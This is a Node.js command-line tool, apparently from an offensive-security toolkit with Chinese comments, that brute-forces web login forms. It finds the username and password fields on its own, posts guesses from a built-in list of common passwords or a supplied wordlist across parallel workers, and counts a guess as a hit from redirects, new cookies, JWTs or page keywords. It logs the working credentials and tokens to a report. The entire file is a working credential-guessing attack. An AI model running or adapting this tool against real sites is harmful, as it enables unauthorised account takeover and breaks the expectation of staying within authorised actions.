#!/usr/bin/env node
import { installWebAuth } from "./_web_auth.mjs";
installWebAuth();
// web_login_brute.mjs — 表单/JSON 登录口字典爆破（零依赖 fetch）
// 用法:
//   node tools/attacks/web_login_brute.mjs http://target/login --user admin
//   node tools/attacks/web_login_brute.mjs http://target/login --user admin --wordlist pass.txt --threads 4 --delay 120 --out hits.json
import { readFileSync, writeFileSync } from "node:fs";
import { parseForms } from "../../web-audit.js";

const BUILTIN = [
  "123456", "password", "12345678", "qwerty", "123456789", "12345", "1234", "111111", "1234567",
  "dragon", "123123", "baseball", "abc123", "football", "monkey", "letmein", "696969", "shadow",
  "master", "666666", "qwertyuiop", "123321", "mustang", "1234567890", "michael", "654321",
  "superman", "1qaz2wsx", "7777777", "121212", "000000", "qazwsx", "123qwe", "killer", "trustno1",
  "jordan", "jennifer", "zxcvbnm", "asdfgh", "hunter", "buster", "soccer", "harley", "batman",
  "andrew", "tigger", "sunshine", "iloveyou", "2000", "charlie", "robert", "thomas", "hockey",
  "ranger", "daniel", "starwars", "112233", "george", "computer", "michelle", "jessica", "pepper",
  "1111", "zxcvbn", "555555", "11111111", "131313", "freedom", "777777", "pass", "666666",
  "admin", "admin123", "admin888", "root", "root123", "toor", "password1", "Passw0rd", "P@ssw0rd",
  "Abc123456", "123qweasd", "q1w2e3r4", "1q2w3e4r", "changeme", "test", "guest", "administrator",
];
const UA = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36";

function parseArgs(argv) {
  const o = { url: "", users: ["admin"], wordlist: "", threads: 3, delay: 120, out: "", encoding: "auto", timeoutMs: 12000 };
  const a = argv.slice(2);
  for (let i = 0; i < a.length; i += 1) {
    const t = a[i];
    if (t === "--user") o.users = String(a[++i] || "admin").split(",");
    else if (t === "--wordlist") o.wordlist = a[++i] || "";
    else if (t === "--threads") o.threads = Math.max(1, Number(a[++i]) || 3);
    else if (t === "--delay") o.delay = Math.max(0, Number(a[++i]) || 0);
    else if (t === "--out") o.out = a[++i] || "";
    else if (t === "--encoding") o.encoding = a[++i] || "auto";
    else if (t === "--timeout") o.timeoutMs = Number(a[++i]) || 12000;
    else if (!t.startsWith("--") && !o.url) o.url = t;
  }
  return o;
}

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const resolveUrl = (base, href) => { try { return new URL(href, base).toString(); } catch { return base; } };

function cookieNames(setCookie) {
  return (setCookie || []).map((c) => String(c).split(";")[0].split("=")[0].trim()).filter(Boolean);
}
function findJwt(text) {
  const m = /eyJ[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]{6,}\.[A-Za-z0-9_-]*/.exec(String(text || ""));
  return m ? m[0] : "";
}

async function req(url, opts = {}) {
  const ctl = new AbortController();
  const timer = setTimeout(() => ctl.abort(), opts.timeoutMs || 12000);
  try {
    const res = await fetch(url, { method: opts.method || "GET", headers: Object.assign({ "user-agent": UA }, opts.headers || {}), body: opts.body, redirect: "manual", signal: ctl.signal });
    let text = "";
    try { text = (await res.text()).slice(0, 20000); } catch { text = ""; }
    let setCookie = [];
    try {
      if (typeof res.headers.getSetCookie === "function") setCookie = res.headers.getSetCookie();
      else if (res.headers.get("set-cookie")) setCookie = [res.headers.get("set-cookie")];
    } catch { setCookie = []; }
    return { ok: true, status: res.status, location: res.headers.get("location") || "", setCookie, text };
  } catch (e) {
    return { ok: false, status: 0, location: "", setCookie: [], text: "", error: String((e && e.message) || e) };
  } finally {
    clearTimeout(timer);
  }
}

const args = parseArgs(process.argv);
if (!args.url) {
  console.error("用法: node tools/attacks/web_login_brute.mjs <url> [--user admin] [--wordlist pass.txt] [--threads 3] [--delay 120] [--out hits.json]");
  process.exit(2);
}

const page = await req(args.url, { timeoutMs: args.timeoutMs });
const forms = parseForms(page.text || "", args.url);
let form = forms.find((f) => f.inputs.some((i) => i.type === "password" || /pass|pwd/i.test(i.name))) || forms[0] || null;
const endpoint = form ? form.action : args.url;
const inputs = form ? form.inputs : [];
const userField = (inputs.find((i) => /user|login|name|email|account/i.test(i.name) && i.type !== "password" && !/pass|pwd/i.test(i.name)) || {}).name || "username";
const passField = (inputs.find((i) => i.type === "password" || /pass|pwd/i.test(i.name)) || {}).name || "password";

let encoding = args.encoding;
if (encoding === "auto") {
  if (form && inputs.length > 0) encoding = "form";
  else if (/\/(api|auth)[^/]*\//.test(endpoint) || /json/i.test((page.text || "").slice(0, 80))) encoding = "json";
  else encoding = "form";
}

function bodyOf(user, pass) {
  return encoding === "json"
    ? JSON.stringify({ [userField]: user, [passField]: pass })
    : new URLSearchParams({ [userField]: user, [passField]: pass }).toString();
}
function headersOf() {
  return { "content-type": encoding === "json" ? "application/json" : "application/x-www-form-urlencoded", referer: args.url };
}

const badUser = "nouser_" + Date.now();
const badPass = "wrong_" + Date.now();
const baseline = await req(endpoint, { method: "POST", headers: headersOf(), body: bodyOf(badUser, badPass), timeoutMs: args.timeoutMs });
const baseNames = new Set(cookieNames(baseline.setCookie));

function hitOf(res) {
  if (!res.ok || res.status === 0) return false;
  if (res.status >= 300 && res.status < 400) {
    return Boolean(res.location) && !/login|signin|auth|error|fail/i.test(res.location);
  }
  if (findJwt(res.text)) return true;
  const newNames = cookieNames(res.setCookie).filter((n) => !baseNames.has(n));
  if (newNames.length > 0) return true;
  const okWord = /admin|dashboard|logout|sign\s*out|管理员|控制台|欢迎/i.test(res.text);
  const badWord = /invalid|incorrect|failed|wrong|denied|错误|失败|不存在/i.test(res.text);
  const delta = Math.abs((res.text || "").length - (baseline.text || "").length) > Math.max(40, (baseline.text || "").length * 0.25);
  return okWord && !badWord && delta;
}

let passwords = BUILTIN;
if (args.wordlist) {
  try {
    passwords = readFileSync(args.wordlist, "utf8").split(/\r?\n/).map((s) => s.trim()).filter(Boolean);
  } catch (e) {
    console.error("读取字典失败: " + (e && e.message || e));
    process.exit(2);
  }
}

const jobs = [];
for (const u of args.users) for (const p of passwords) jobs.push([u, p]);
let next = 0;
let tried = 0;
const hits = [];
let stop = false;

async function worker() {
  while (!stop) {
    const idx = next;
    next += 1;
    if (idx >= jobs.length) return;
    const [u, p] = jobs[idx];
    const res = await req(endpoint, { method: "POST", headers: headersOf(), body: bodyOf(u, p), timeoutMs: args.timeoutMs });
    tried += 1;
    if (hitOf(res)) {
      const hit = { user: u, pass: p, status: res.status, length: (res.text || "").length, location: res.location || undefined, token: findJwt(res.text) || undefined, cookieNames: cookieNames(res.setCookie) };
      hits.push(hit);
      console.log(`HIT user=${u} pass=${p} status=${res.status} len=${hit.length}` + (hit.location ? ` -> ${hit.location}` : ""));
      stop = true;
      return;
    }
    if (args.delay > 0) await sleep(args.delay);
  }
}

const workers = [];
for (let i = 0; i < args.threads; i += 1) workers.push(worker());
await Promise.all(workers);

const report = { target: { url: args.url, endpoint, encoding, userField, passField }, tried, total: jobs.length, hits, verdict: hits.length ? "hit" : "no-hit" };
if (args.out) {
  writeFileSync(args.out, JSON.stringify(report, null, 2) + "\n", "utf8");
  console.log("report written: " + args.out);
}
console.log(`BRUTE-DONE tried=${tried}/${jobs.length} hits=${hits.length}`);
process.exit(hits.length ? 0 : 1);
